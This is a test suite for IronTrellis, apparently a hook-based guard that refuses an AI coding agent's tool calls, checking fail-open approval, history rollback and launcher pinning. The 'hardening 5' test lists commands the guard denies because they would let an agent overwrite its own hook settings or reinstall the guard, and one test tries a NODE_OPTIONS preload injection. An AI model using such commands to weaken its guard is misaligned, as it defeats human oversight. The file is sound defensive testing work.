  if (!LAUNCH_PART_ONLY) { // LAUNCH_PART_ONLY (a disposable Linux account): the hook-route half needs the test account and is left out
  const refusedHook = viaWrapper();
  assert.equal(refusedHook.status, 2, "failOpen off: refused");
  assert.match(refusedHook.stderr, /READ_UNAVAILABLE|ENOTREGULAR|not a regular file/, "failOpen off: the refusal names the read failure: " + refusedHook.stderr);
  if (MAC) assert.match(refusedHook.stderr, /^\nIronTrellis · DENY: The history, its key file or its pinned head cannot be read\. \[READ_UNAVAILABLE EACCES\] /, "failOpen off: the read failure, by its code");
  }
  // MR-582 A: the exit-only check that stood here (L 5eac00c4, line 600: "failOpen off: refused by the plugin too") is the row ROUTE-LAUNCH-600 below, with its exact bytes, on a disposable Linux account.
  writeFileSync(configFile, `${JSON.stringify({ ...config, failOpen: true }, null, 2)}\n`);
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): "failOpen": true in the project file is a change the account has not approved (refused, and
    // it switches nothing on); fail-open is the operator's approval with --fail-open. The approval reads the history, so the
    // history is readable while it is given.
    assertUnapproved(viaWrapper(), "failOpen written into the project file, not approved");
    chmodSync(history, 0o600);
    assert.equal(s.approve({ failOpen: true }), true, "the operator approves the project with fail-open");
    chmodSync(history, 0o000);
  }
  for (const [route, r] of [["hook", viaWrapper()]]) {
    assert.equal(r.status, 0, `${route}: ${r.stderr}`);
    assert.match(JSON.parse(r.stdout).systemMessage, /IronTrellis could not check this call and lets it through \("failOpen": true\)/, route);
    assert.match(r.stderr, /READ_UNAVAILABLE|ENOTREGULAR|not a regular file/, `${route}: genuine filesystem read failure`);
  }
  if (MAC) {
    // rc.4: a history that is no longer the approved regular file (a directory in its place, or gone) is refused for the account record, fail-open or not.
    chmodSync(history, 0o600); renameSync(history, history + ".aside"); mkdirSync(history);
    assertUnapproved(viaWrapper(), "fail-open approved, a directory in the history's place");
    rmSync(history, { recursive: true }); renameSync(history + ".aside", history);
  }
  // A guard that cannot start (its dist/ gone) cannot read failOpen: refused.
  const crash = join(s.root, "crash-hooks"); mkdirSync(join(crash, "bin"), { recursive: true });
  writeFileSync(join(crash, "package.json"), JSON.stringify({ name: "@ramex-labs/irontrellis-hooks" })); writeFileSync(join(crash, "bin", "irontrellis-hook.mjs"), "import './missing-dist.js';\n");
  assertFailureRefused(viaWrapper(join(realpathSync(crash), "bin", "irontrellis-hook.mjs")), "PreToolUse", BLOCK_ON_FAILURE, "a guard that cannot start");
});

test("failOpen never allows a missing pinned history: rollback is refused on both routes", { skip: LINUX_ACCOUNT_SKIP }, (t) => {
  const s = sandbox();
  s.init("write-file");
  s.hook("SessionStart", ev.start(s));
  const configFile = join(s.project, "irontrellis-hook.json");
  writeFileSync(configFile, `${JSON.stringify({ ...JSON.parse(readFileSync(configFile, "utf8")), failOpen: true })}\n`);
  if (MAC) assert.equal(s.approve({ failOpen: true }), true, "the operator approves the project with fail-open (MR-586 addendum 9 (a): the project file's own failOpen switches nothing on)");
  const history = historyOf(s);
  renameSync(history, `${history}.aside`); // retain original; leave its pin intact
  const call = JSON.stringify(ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" }));
  // MR-464: the hook route as the host runs it (Windows: the exec form); MR-465: the plugin route with a POSIX sh, if any.
  launchPartUnreachable(t); // MR-586 addendum 18: this row's launch.sh part is an F2 named skip (the plugin route is ruled dropped; it has no rc.4 body: support/dropped-route.mjs pluginPartWithoutBodySkip): a named skipped subtest, never a pass
  const routes = [["hook", () => runHookEntry(hookEntryProgram, process.execPath, realpathSync(BIN), "PreToolUse", { cwd: s.project, input: call, env: s.env })]];
  for (const [route, runRoute] of routes) {
    const result = runRoute();
    assert.equal(result.status, 2, `${route}: ${result.stderr}`);
    assert.equal(result.stdout, "", `${route}: no failOpen reply`);
    // rc.4 (MR-586 addendum 9 (a)): the account record names the history; with it gone the call is refused for the record, before the pin is compared (the reason is the account's sentence, not ROLLBACK_DETECTED).
    if (MAC) { assertUnapproved(result, route + ": fail-open approved, the pinned history gone"); continue; }
    assert.match(result.stderr, /ROLLBACK_DETECTED.*BEHIND_PIN/, route);
  }
});

test("hardening 5: clustered sort and xxd options, npx and corepack before a package manager, more git commands that write the work tree", { skip: LINUX_ACCOUNT_SKIP }, () => {
  const s = guarded();
  for (const command of ["sort -uo .claude/settings.json a", "sort -ro .claude/x a", "xxd -pr .claude/x", "npx npm@10 i -g x", "npx -y npm i -g @ramex-labs/irontrellis-hooks", "corepack npm install -g x", "corepack pnpm add -g x",
    "git pull", "git merge other", "git rebase main", "git cherry-pick abc123", "git revert abc123", "git read-tree -u HEAD", "git read-tree -mu HEAD"]) s.denied("Bash", { command }, command);
  for (const command of ["sort -u .claude/settings.json", "xxd -p .claude/x", "npx prettier --check src", "git read-tree HEAD", "git log --oneline"]) s.notProtected("Bash", { command }, command);
});

test("failOpen comes from the config the session was admitted under: a config at the event's cwd or named in the environment later does not change it", { skip: LINUX_ACCOUNT_SKIP }, () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): fail-open comes from the operator's approval alone. A config at the event's cwd, one named
    // in the environment, and "failOpen": true written into the approved project file itself change nothing.
    const a = sandbox();
    a.init("write-file");
    assert.equal(a.hook("SessionStart", ev.start(a)).code, 0, "the session starts");
    const recordOf = () => join(a.state, "route-sessions", createHash("sha256").update("cc-1", "utf8").digest("hex") + ".json");
    const configFile = join(a.project, "irontrellis-hook.json"), approved = readFileSync(configFile, "utf8");
    assert.equal(JSON.parse(readFileSync(recordOf(), "utf8")).config, realpathSync(configFile), "the hook route records the admitted config");
    const other = join(a.root, "other"); mkdirSync(other);
    const lenient = join(other, "irontrellis-hook.json");
    writeFileSync(lenient, JSON.stringify({ ...JSON.parse(approved), failOpen: true }, null, 2) + "\n");
    let n = 0;
    const tool = (extra, cwd = a.project, payload = ev.tool(a, "Write", { file_path: join(a.project, "a.txt"), content: "x" }, "cc-1", "toolu_fo" + ++n)) => a.run(["claude-code", "PreToolUse"], { stdin: JSON.stringify({ ...payload, cwd }), extra });
    assertDenyIs(tool({ IRONTRELLIS_HOOK_CONFIG: lenient }, a.project, { ...ev.tool(a, "Bash", { command: "ls" }), tool_name: 7 }), INPUT_INVALID, "a malformed event, the env names a failOpen config");
    const history = unopenableHistory(a);
    const READ_FAILURE = /^\nIronTrellis · DENY: The history, its key file or its pinned head cannot be read\. \[READ_UNAVAILABLE EACCES\] /;
    assertUnapproved(tool({}, other), "a load error, the event's cwd in a folder with a failOpen config of its own (not approved)");
    const byEnv = tool({ IRONTRELLIS_HOOK_CONFIG: lenient });
    assert.equal(byEnv.code, 2, "a load error, the env names a failOpen config: refused: " + byEnv.stdout + byEnv.stderr); assert.equal(byEnv.stdout, "", "no fail-open reply"); assert.match(byEnv.stderr, READ_FAILURE, "refused for the read failure");
    writeFileSync(configFile, JSON.stringify({ ...JSON.parse(approved), failOpen: true }, null, 2) + "\n");
    assertUnapproved(tool({}), "failOpen written into the approved project file: not approved, and nothing is let through");
    // The operator's approval with fail-open is honoured (it reads the history, so the history is readable while it is given).
    chmodSync(history, 0o600);
    assert.equal(a.approve({ failOpen: true }), true, "the operator approves the project with fail-open");
    chmodSync(history, 0o000);
    const passed = tool({});
    assert.equal(passed.code, 0, "fail-open approved: let through: " + passed.stderr); assert.match(passed.json.systemMessage, /^IronTrellis could not check this call and lets it through \("failOpen": true\): irontrellis-hook: The history, its key file or its pinned head cannot be read\. \[READ_UNAVAILABLE EACCES\] /, "the fail-open warning names the read failure");
    chmodSync(history, 0o600);
    assert.equal(existsSync(recordOf()), true, "the session's route record came along with the account's state");
    a.hook("SessionEnd", { session_id: "cc-1", cwd: a.project, hook_event_name: "SessionEnd", reason: "exit" });
    assert.equal(existsSync(recordOf()), false, "the final SessionEnd forgets the session's route");
    return;
  }
  const s = sandbox();
  s.init("write-file");
  s.hook("SessionStart", ev.start(s));
  const record = join(s.state, "route-sessions", `${createHash("sha256").update("cc-1", "utf8").digest("hex")}.json`);
  const configFile = join(s.project, "irontrellis-hook.json");
  assert.equal(JSON.parse(readFileSync(record, "utf8")).config, realpathSync(configFile), "the hook route records the admitted config");
  // Another folder with a failOpen config (the agent cannot write one; a second project of the user's could hold one).
  const other = join(s.root, "other"); mkdirSync(other);
  const lenient = join(other, "irontrellis-hook.json");
  writeFileSync(lenient, `${JSON.stringify({ ...JSON.parse(readFileSync(configFile, "utf8")), failOpen: true }, null, 2)}\n`);
  const tool = (extra, payload = ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" })) => s.run(["claude-code", "PreToolUse"], { stdin: JSON.stringify({ ...payload, cwd: other }), extra });
  // A malformed event and an ordinary read error: refused, whatever the event's cwd or the env names.
  const malformedCall = tool({ IRONTRELLIS_HOOK_CONFIG: lenient }, { ...ev.tool(s, "Bash", { command: "ls" }), tool_name: 7 });
  assert.equal(malformedCall.code, 2, "malformed, env names a failOpen config");
  assert.match(malformedCall.stderr, /^\nIronTrellis · DENY: .*\[HOOK_INPUT_INVALID\]/, malformedCall.stderr);
  const history = unreadableHistory(s);
  const loadErrorAtCwd = tool({});
  assert.equal(loadErrorAtCwd.code, 2, "load error, a failOpen config at the event's cwd");
  assert.match(loadErrorAtCwd.stderr, /^\nIronTrellis · DENY: /, loadErrorAtCwd.stderr);
  const loadErrorByEnv = tool({ IRONTRELLIS_HOOK_CONFIG: lenient });
  assert.equal(loadErrorByEnv.code, 2, "load error, the env names a failOpen config");
  assert.match(loadErrorByEnv.stderr, /^\nIronTrellis · DENY: /, loadErrorByEnv.stderr);
  // The admitted config's own failOpen is honoured.
  writeFileSync(configFile, `${JSON.stringify({ ...JSON.parse(readFileSync(configFile, "utf8")), failOpen: true }, null, 2)}\n`);
  const passed = tool({});
  assert.equal(passed.code, 0); assert.match(passed.json.systemMessage, /lets it through \("failOpen": true\)/);
  rmSync(history, { recursive: true });
  renameSync(`${history}.aside`, history);
  // The final SessionEnd forgets the session's route.
  s.hook("SessionEnd", { session_id: "cc-1", cwd: s.project, hook_event_name: "SessionEnd", reason: "exit" });
  assert.equal(existsSync(record), false);
});

// ---------------------------------------------------------------- two copies of the guard

// MR-473: this test's async spawns (runAsync) are bounded only by its own timeout (pnpm test passes no --test-timeout).
test("two copies of the guard: one admission (the key intact), one refusal per tool call, one handover per stop", withLinuxAccountSkip({ timeout: 60_000 }), async () => {
  const s = sandbox();
  s.init();
  const [a, b] = await Promise.all([s.runAsync(["claude-code", "SessionStart"], JSON.stringify(ev.start(s))), s.runAsync(["claude-code", "SessionStart"], JSON.stringify(ev.start(s)))]);
  assert.equal(a.code, 0, a.stderr); assert.equal(b.code, 0, b.stderr);
  // The hook also admits its own connector session (hooks:<host>:…); this host session is admitted once.
  const admitted = openHistoryStore(historyOf(s)).state().events.filter((e) => e.type === "RUNTIME_SESSION_ADMITTED" && String(e.data.sessionId).startsWith("session:cc-1"));
  assert.equal(admitted.length, 1, JSON.stringify(admitted.map((e) => e.data.sessionId)));
  const keyFile = join(`${historyOf(s)}.sessions`, `${createHash("sha256").update("cc-1", "utf8").digest("hex")}.json`);
  assert.equal(typeof JSON.parse(readFileSync(keyFile, "utf8")).privateKey, "string", "the session key is intact");
  const tool = JSON.stringify(ev.tool(s, "Bash", { command: "ls" }, "cc-1", "toolu_same"));
  const [d1, d2] = await Promise.all([s.runAsync(["claude-code", "PreToolUse"], tool), s.runAsync(["claude-code", "PreToolUse"], tool)]);
  for (const d of [d1, d2]) { assert.equal(d.code, 2, d.stdout + d.stderr); assert.equal(d.stdout, ""); assert.match(d.stderr, /^\nIronTrellis · DENY: /); }
  assertDeny(s.hook("PreToolUse", JSON.parse(tool)));
  assert.equal(typesOf(s).filter((t) => t === "REQUEST_REFUSED").length, 1, "one refusal for one tool call");
  const [h1, h2] = await Promise.all([s.runAsync(["claude-code", "Stop"], JSON.stringify(ev.stop(s))), s.runAsync(["claude-code", "Stop"], JSON.stringify(ev.stop(s)))]);
  assert.equal(h1.code, 0, h1.stderr); assert.equal(h2.code, 0, h2.stderr);
  const handover = join(`${historyOf(s)}.handovers`, `${createHash("sha256").update("cc-1", "utf8").digest("hex")}.json`);
  assert.equal(JSON.parse(readFileSync(handover, "utf8")).hostSessionId, "cc-1");
});

// ---------------------------------------------------------------- the plugin's files and launcher

test("plugin files: manifest, marketplace, the four hooks with install's timeouts, the skill's front matter", () => {
  const manifest = JSON.parse(readFileSync(join(PLUGIN, ".claude-plugin", "plugin.json"), "utf8"));
  assert.equal(manifest.name, "irontrellis");
  const pkg = JSON.parse(readFileSync(join(PLUGIN, "..", "..", "packages", "hooks", "package.json"), "utf8"));
  assert.equal(manifest.version, pkg.version);
  // The icon (BRAND-001: the badge for app icons): a square PNG in the plugin, 512 to 2048 px (Claude Code's validator), the brand kit's file.
  assert.equal(manifest.icon, "./assets/irontrellis-badge-512.png");
  const icon = readFileSync(join(PLUGIN, manifest.icon));
  assert.deepEqual([...icon.subarray(0, 8)], [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a], "a PNG");
  assert.deepEqual([icon.readUInt32BE(16), icon.readUInt32BE(20)], [512, 512], "512 × 512");
  assert.ok(icon.length < 2 * 1024 * 1024);
  assert.deepEqual(icon, readFileSync(join(PLUGIN, "..", "..", "brand", "logo", "png", "irontrellis-badge-512.png")), "the brand kit's badge, unchanged");
  const market = JSON.parse(readFileSync(join(PLUGIN, "..", "..", ".claude-plugin", "marketplace.json"), "utf8"));
  assert.equal(market.name, "irontrellis");
  // The marketplace's description is a first prominent mention in marketing text: IronTrellis™ (founder 4bz, BRAND-001 p. 8).
  assert.match(market.metadata.description, /^IronTrellis™: /);
  assert.equal(resolve(PLUGIN, "..", "..", market.plugins[0].source), PLUGIN);
  const hooks = JSON.parse(readFileSync(join(PLUGIN, "hooks", "hooks.json"), "utf8")).hooks;
  assert.deepEqual(Object.fromEntries(Object.entries(hooks).map(([e, g]) => [e, g[0].hooks[0].timeout])), { SessionStart: 30, PreToolUse: 30, Stop: 30, SessionEnd: 10 });
  for (const [e, g] of Object.entries(hooks)) assert.equal(g[0].hooks[0].command, `/bin/sh "\${CLAUDE_PLUGIN_ROOT}/scripts/launch.sh" ${e}`);
  // post5-11 (KI 61): a PreToolUse hook that times out refuses the call; the other events carry no onFailure.
  assert.deepEqual(Object.fromEntries(Object.entries(hooks).map(([e, g]) => [e, g[0].hooks[0].onFailure ?? null])), { SessionStart: null, PreToolUse: "block", Stop: null, SessionEnd: null });
  assert.equal(existsSync(join(PLUGIN, "scripts", "launch.mjs")), false, "no node launcher looked up on PATH");
  const skill = readFileSync(join(PLUGIN, "skills", "irontrellis-handover", "SKILL.md"), "utf8");
  assert.match(skill, /^---\nname: irontrellis-handover\ndescription: .+\n---\n/);
});

test("launcher (launch.sh), rc.4: the pinned node and launcher by absolute path with plugin claude-code <event> --entry=plugin.v1, exit 2 only for PreToolUse; the pin is read only from the account's guard folder; without a pin, or with a pinned node that is missing, every event is refused", { skip: LAUNCH_SH_SKIP }, (t) => {
  // MR-465: launch.sh is the plugin route on every OS; on Windows it needs a POSIX sh (Git Bash), or the premise is asserted (pluginRoute).
  const sh = launchSh(t);
  if (sh === undefined) return;
  // The rc.4 body (MR-586 addendum 11 item 4), on a disposable Linux account (launchRow: the account's own guard folder, with
  // account.json made by a real install, and no pin there before the row). Every expected text is launch.sh's own at the cited
  // line (ROUTE-LAUNCH-TEXTS-RC4 holds each to the script) or the stand-in launcher's. The tool-call answers of the positions
  // 600, 755, 764, 769, 779 and 789 are the ROUTE-LAUNCH rows below and are not repeated here.
  // Claims of the rc.3 body with no rc.4 counterpart, removed: the "Choose one" notice from an irontrellis-hook found on PATH
  // and the static "not installed" notice (launch.sh looks nothing up on PATH and prints no notice); "nothing is set up:
  // nothing to refuse" (reversed: without a pin every event is refused, ROUTE-LAUNCH-789 for a tool call); pin-runtime writing
  // the pin (it refuses; the pin is install --plugin's); a pin under a scratch IRONTRELLIS_HOME (never read: asserted below).
  launchRow(({ root, project, node, standIn, setPin, unpin, launch, control }) => {
    const others = [["SessionStart", JSON.stringify({ session_id: "route-launch", cwd: project, hook_event_name: "SessionStart", source: "startup" })], ["Stop", JSON.stringify({ session_id: "route-launch", cwd: project, hook_event_name: "Stop", stop_hook_active: false })],
      ["SessionEnd", JSON.stringify({ session_id: "route-launch", cwd: project, hook_event_name: "SessionEnd", reason: "exit" })]];
    const answer = (r) => ({ status: r.status, stdout: r.stdout, stderr: r.stderr });
    // 1. No pin: every other event is refused too, at exit 1 (a warning), with launch.sh's own line (9 for SessionStart, 10 for the rest).
    unpin();
    for (const [event, input] of others) assert.deepEqual(answer(launch({}, event, input)), { status: 1, stdout: "", stderr: event === "SessionStart" ? LAUNCH_REINSTALL : LAUNCH_PLUGIN_UNVERIFIED }, "no pin, " + event);
    // 2. The pin is read only from the account's own guard folder: a complete pin on a launcher that would allow, planted where the
    // caller's HOME and IRONTRELLIS_HOME point (with an account.json beside it), is never read. Still the account refusal (line 6).
    const callerHome = join(root, "caller-home"), callerGuard = join(callerHome, ".irontrellis", "guard"), callerState = join(root, "caller-state");
    const wouldAllow = launcherPackage(root, "would-allow-hooks", HOOKS_PACKAGE, WOULD_ALLOW_SOURCE);
    mkdirSync(callerGuard, { recursive: true, mode: 0o700 }); mkdirSync(callerState, { mode: 0o700 });
    for (const dir of [callerHome, join(callerHome, ".irontrellis"), callerGuard, callerState]) chmodSync(dir, 0o700);
    writeFileSync(join(callerGuard, "account.json"), "{}\n", { mode: 0o600 });
    for (const dir of [callerGuard, callerState]) writeFileSync(join(dir, "plugin-runtime"), node + "\n" + wouldAllow + "\n", { mode: 0o600 });
    assert.deepEqual(answer(launch({ HOME: callerHome, IRONTRELLIS_HOME: callerState, CLAUDE_PROJECT_DIR: project })), { status: 2, stdout: "", stderr: LAUNCH_ACCOUNT_REFUSAL }, "a pin named by the caller's HOME and IRONTRELLIS_HOME is not read: refused as with no pin");
    // 3. The pinned node and launcher by absolute path, with the plugin's arguments; a blocking answer (exit 2) is exit 2 on
    // PreToolUse only (the control: ROUTE-LAUNCH-755's answer) and exit 1, a warning, on every other event (run: launch.sh line 72).
    control();
    for (const [event, input] of others) assert.deepEqual(answer(launch({}, event, input)), { status: 1, stdout: "", stderr: standInLine(event) }, "the stand-in's exit 2 on " + event + " is only a warning; its own line, nothing added");
    // 4. NODE_OPTIONS of the caller does not reach the pinned node. The premise first: given to that node directly, it does run the preload.
    const marker = join(root, "node-options-ran"), preload = join(root, "preload.cjs");
    writeFileSync(preload, "require(\"node:fs\").writeFileSync(" + JSON.stringify(marker) + ", \"x\");\n");
    bounded(spawnSync(node, [standIn, "plugin", "claude-code", "PreToolUse", "--entry=plugin.v1"], { cwd: project, input: "{}", encoding: "utf8", env: { PATH: "/usr/bin:/bin", NODE_OPTIONS: "--require=" + preload }, timeout: LIMIT_MS }), "the stand-in launcher, started directly");
    assert.equal(existsSync(marker), true, "premise: NODE_OPTIONS given to the pinned node itself runs the preload");
    rmSync(marker);
    assert.deepEqual(answer(launch({ NODE_OPTIONS: "--require=" + preload })), { status: 2, stdout: "", stderr: STAND_IN_LINE }, "with NODE_OPTIONS in the caller's environment the pinned launcher is started as before");
    assert.equal(existsSync(marker), false, "NODE_OPTIONS did not reach the guard's node");
    // 5. A pinned node that is missing (the launcher's package is in order): a tool call is refused with the no-answer line (fail:
    // launch.sh line 46), every other event is exit 1 with no line at all (fail: line 45).
    setPin(standIn, join(root, "no-such-node"));
    assert.deepEqual(answer(launch()), { status: 2, stdout: "", stderr: LAUNCH_NO_ANSWER }, "a missing pinned node refuses the tool call");
    for (const [event, input] of others) assert.deepEqual(answer(launch({}, event, input)), { status: 1, stdout: "", stderr: "" }, "a missing pinned node on " + event + ": a warning, exit 1, no line");
  });
});

// ---------------------------------------------------------------- MR-582 A: six launch.sh positions on a disposable Linux account

// The rc.4 launch.sh starts again with only PATH and LC_ALL and reads its pin from the OS account's own guard folder
// (<passwd home>/.irontrellis/guard/plugin-runtime, beside account.json) and from nowhere else: the caller's HOME,
// IRONTRELLIS_HOME and CLAUDE_PROJECT_DIR do not reach it. A scratch home therefore cannot stand in, and the six exit-only
// checks that stood in the two tests above (L 5eac00c4, lines 600, 755, 764, 769, 779 and 789) are the rows below, each with
// the exact bytes of its branch (MR-582 A; Astra's index 86 supplement 01, "one branch per position"). They run only on a
// DISPOSABLE Linux account and are a NAMED skip everywhere else: skipped, not passed.
//   The run script, as that account (STEP1_REAL_INSTALL_HOME = its home, HOME the same):
//     1. node test/support/step1-real-install.mjs prepare <slots> claude-code run-shell   (a real, typed install: account.json)
//     2. ROUTE_LAUNCH_ROWS=disposable-account, this file with --test-name-pattern=^ROUTE-LAUNCH-
//     3. node test/support/step1-real-install.mjs remove-all
//   Each row checks its premise itself (the account folders and account.json as launch.sh lines 101 to 112 require, and no
//   pin there yet), writes the pin of its position into the account's guard folder, and removes it again whatever happens.
//   Each refusal row first shows the control with the same account state: with a stand-in launcher pinned, launch.sh starts
//   it and passes its answer through. So a refusal is the pin's, not the account's. The guard of such a run looks at a
//   scratch home (the rows write the account home by design; MR-581 addendum 4).
// The texts, with their final line feed (launch.sh at L; Astra's production.json of 20 December 2026):
const LAUNCH_ACCOUNT_REFUSAL = "IronTrellis could not verify this project's hook configuration. The call is refused. Upgrading means reinstalling. Run irontrellis-hook install in your own terminal.\n"; // line 6, 166 bytes
const LAUNCH_NO_ANSWER = "IronTrellis could not confirm a hook answer. The call is refused. [HOOK_NO_ANSWER] Have the operator run irontrellis doctor in their own terminal before retrying.\n"; // line 46, 163 bytes
// The guard's own refusal of an account it cannot verify, in Claude Code's blocking form (src/hook.ts accountHookRefusal), 188 bytes.
const GUARD_ACCOUNT_DENY = "\nIronTrellis · DENY: IronTrellis could not verify this project's hook configuration. The call is refused. Upgrading means reinstalling. Run irontrellis-hook install in your own terminal.\n";
const STAND_IN_LINE = "stand-in launcher: plugin claude-code PreToolUse --entry=plugin.v1\n";
/** The stand-in launcher's own line for an event: its arguments as launch.sh passes them (run: "$@" plugin claude-code "$event" --entry=plugin.v1). */
const standInLine = (event) => "stand-in launcher: plugin claude-code " + event + " --entry=plugin.v1\n";
// launch.sh's two other refusals of an account it cannot use (registration_required), for the events that are not tool calls, each at exit 1:
const LAUNCH_REINSTALL = GUARD_ACCOUNT_REINSTALL + "\n"; // line 9, SessionStart: the guard's ACCOUNT_REINSTALL (src/guard-entry.ts)
const LAUNCH_PLUGIN_UNVERIFIED = "IronTrellis could not verify the plugin installation.\n"; // line 10, any other event (Stop, SessionEnd): launch.sh's own literal
const STAND_IN_SOURCE = "import { writeSync } from \"node:fs\";\nwriteSync(2, \"stand-in launcher: \" + process.argv.slice(2).join(\" \") + \"\\n\");\nprocess.exit(2);\n";
const WOULD_ALLOW_SOURCE = "process.exit(0);\n"; // a launcher that would let the call through if launch.sh started it
const HOOKS_PACKAGE = "@ramex-labs/irontrellis-hooks";
const ROUTE_LAUNCH_ROWS = process.env.ROUTE_LAUNCH_ROWS;
const sha256Of = (text) => createHash("sha256").update(text, "utf8").digest("hex");

/** false when the rows run here; else the reason they are skipped. */
function launchRowsGate() {
  const why = "launch.sh reads its pin only from the real account's guard folder (<passwd home>/.irontrellis/guard/plugin-runtime), so the row needs a disposable Linux account";
  if (process.platform !== "linux") return why + "; this is " + process.platform + ". Skipped, not passed: the row runs on the Linux rental.";
  if (ROUTE_LAUNCH_ROWS === undefined || ROUTE_LAUNCH_ROWS === "") return why + " (never the founder's): set STEP1_REAL_INSTALL_HOME to its home and ROUTE_LAUNCH_ROWS=disposable-account after a real install made its account.json (support/step1-real-install.mjs prepare). Skipped, not passed.";
  return false;
}

/** The disposable account, with the premise of launch.sh lines 101 to 112 checked. Throws, before anything is written, when the account may not be used. */
function launchAccount() {
  assert.equal(ROUTE_LAUNCH_ROWS, "disposable-account", "ROUTE_LAUNCH_ROWS must be disposable-account; nothing was written");
  assert.equal(process.platform, "linux", "only on Linux; nothing was written");
  const real = realInstall(); // throws when STEP1_REAL_INSTALL_HOME is refused (a home under /Users, root, another HOME, a host session)
  assert.notEqual(real, undefined, "STEP1_REAL_INSTALL_HOME names the disposable account's home; nothing was written");
  const uid = process.getuid(), pin = join(real.guard, "plugin-runtime");
  const seen = (path) => { const st = entryAt(path); return st === undefined ? "absent" : [st.isDirectory() ? "dir" : st.isFile() ? "file" : "other", st.uid, (st.mode & 0o7777).toString(8), st.nlink, st.size > 0].join(":"); };
  for (const dir of [real.home, join(real.home, ".irontrellis")]) assert.match(seen(dir), new RegExp("^dir:" + uid + ":7[0145][0145]:"), "the premise (launch.sh line 104): " + dir + " is the account's own folder, not writable by others");
  assert.match(seen(real.guard), new RegExp("^dir:" + uid + ":700:"), "the premise (launch.sh line 106): the guard folder is the account's own, 0700");
  assert.equal(seen(real.account), "file:" + uid + ":600:1:true", "the premise (launch.sh lines 109 to 111): account.json is the account's own regular file, 0600, one link, not empty (made by a real install before the run)");
  assert.equal(seen(pin), "absent", "the premise: no plugin-runtime stands in the guard folder before the row (one that does is not this row's to replace)");
  assert.deepEqual(real.entries().filter((e) => e.host === "claude-code" && e.scope === "user").length, 0, "the premise: the account holds no user-scope Claude Code entry");
  return { real, pin };
}

/** A package folder with one launcher file; returns the launcher's physical path. The version is the one launch.sh line 139 requires. */
function launcherPackage(root, folder, name, source, bin = "bin", file = "irontrellis-hook.mjs") {
  const dir = join(root, folder); mkdirSync(join(dir, bin), { recursive: true });
  writeFileSync(join(dir, "package.json"), JSON.stringify({ name, version: "1.0.0-rc.5" }) + "\n");
  writeFileSync(join(dir, bin, file), source);
  return join(realpathSync(dir), bin, file);
}

/** One row: the account, a scratch project, the pin writer, launch.sh as the host starts it for PreToolUse, and the control. The pin is removed whatever happens. */
function launchRow(body) {
  const { real, pin } = launchAccount();
  const root = fresh("irontrellis-route-launch-"), project = join(root, "project"); mkdirSync(project);
  const node = realpathSync(process.execPath), accountBefore = sha256Of(readFileSync(real.account, "utf8"));
  const call = JSON.stringify({ session_id: "route-launch", cwd: project, hook_event_name: "PreToolUse", tool_name: "Bash", tool_input: { command: "ls" }, tool_use_id: "toolu_1" });
  const unpin = () => rmSync(pin, { force: true });
  const setPin = (launcher, pinnedNode = node) => { unpin(); writeFileSync(pin, pinnedNode + "\n" + launcher + "\n", { mode: 0o600, flag: "wx" }); chmodSync(pin, 0o600); };
  const launch = (extra = {}, event = "PreToolUse", input = call) => bounded(spawnSync("/bin/sh", [LAUNCH, event], { cwd: project, input, encoding: "utf8", env: { HOME: real.home, PATH: "/usr/bin:/bin", ...extra }, timeout: LIMIT_MS }), "launch.sh " + event);
  const standIn = launcherPackage(root, "stand-in-hooks", HOOKS_PACKAGE, STAND_IN_SOURCE);
  const control = () => {
    setPin(standIn);
    const r = launch();
    assert.deepEqual({ status: r.status, stdout: r.stdout, stderr: r.stderr }, { status: 2, stdout: "", stderr: STAND_IN_LINE }, "the control: with the stand-in launcher pinned, launch.sh starts it and passes its exit 2 and its own line through");
  };
  try { body({ real, root, project, node, standIn, setPin, unpin, launch, control }); } finally { unpin(); }
  assert.equal(entryAt(pin), undefined, "the row's pin is removed");
  assert.equal(sha256Of(readFileSync(real.account, "utf8")), accountBefore, "account.json keeps its bytes");
}

test("ROUTE-LAUNCH-TEXTS (MR-582 A): the expected lines of the six rows are launch.sh's own (lines 6 and 46) and the guard's fixed account refusal, by bytes and digest", () => {
  assert.deepEqual([Buffer.byteLength(LAUNCH_ACCOUNT_REFUSAL), sha256Of(LAUNCH_ACCOUNT_REFUSAL)], [166, "6e8e1946d5a8de42680c2cab95c8a48c31e9642c662b6d15b3fe92b5d87da479"], "the account refusal, as indexed");
  assert.deepEqual([Buffer.byteLength(LAUNCH_NO_ANSWER), sha256Of(LAUNCH_NO_ANSWER)], [163, "e8ef749f1ffc2745875ed75d08fc618514773b66625119927290142e446d4cae"], "no confirmed answer, as indexed");
  const script = readFileSync(LAUNCH, "utf8"), inShell = (line) => "printf \"%s\\n\" \"" + line.slice(0, -1).replaceAll("'", "'\"'\"'") + "\" >&2";
  assert.ok(script.includes(inShell(LAUNCH_ACCOUNT_REFUSAL)), "launch.sh prints the account refusal");
  assert.ok(script.includes(inShell(LAUNCH_NO_ANSWER)), "launch.sh prints the no-answer line");
  assert.equal(LAUNCH_ACCOUNT_REFUSAL, ACCOUNT_REFUSAL + "\n", "the same sentence as the guard's ACCOUNT_REFUSAL (src/guard-entry.ts)");
  assert.equal(GUARD_ACCOUNT_DENY, "\nIronTrellis · DENY: " + LAUNCH_ACCOUNT_REFUSAL, "the guard's blocking form of it for Claude Code");
  assert.equal(Buffer.byteLength(GUARD_ACCOUNT_DENY), 188);
});

test("ROUTE-LAUNCH-600 (MR-582 A), disposable Linux account: a project with no account record is refused through the plugin's launch.sh by the guard itself, whatever its failOpen: exit 2, nothing on stdout, the guard's account refusal in Claude Code's blocking form, whole", { skip: launchRowsGate() }, () => {
  launchRow(({ real, project, setPin, launch, control }) => {
    control();
    assert.equal(real.entries().filter((e) => e.project?.path === project).length, 0, "the premise: the project has no account record");
    // The real launcher of this checkout: launch.sh accepts the pin and starts the guard, which finds no record for the project.
    writeFileSync(join(project, "irontrellis-hook.json"), JSON.stringify({ failOpen: true }) + "\n");
    setPin(realpathSync(BIN));
    const r = launch();
    assert.deepEqual({ status: r.status, stdout: r.stdout, stderr: r.stderr }, { status: 2, stdout: "", stderr: GUARD_ACCOUNT_DENY }, "refused by the guard, not by launch.sh: the 188-byte blocking form");
  });
});

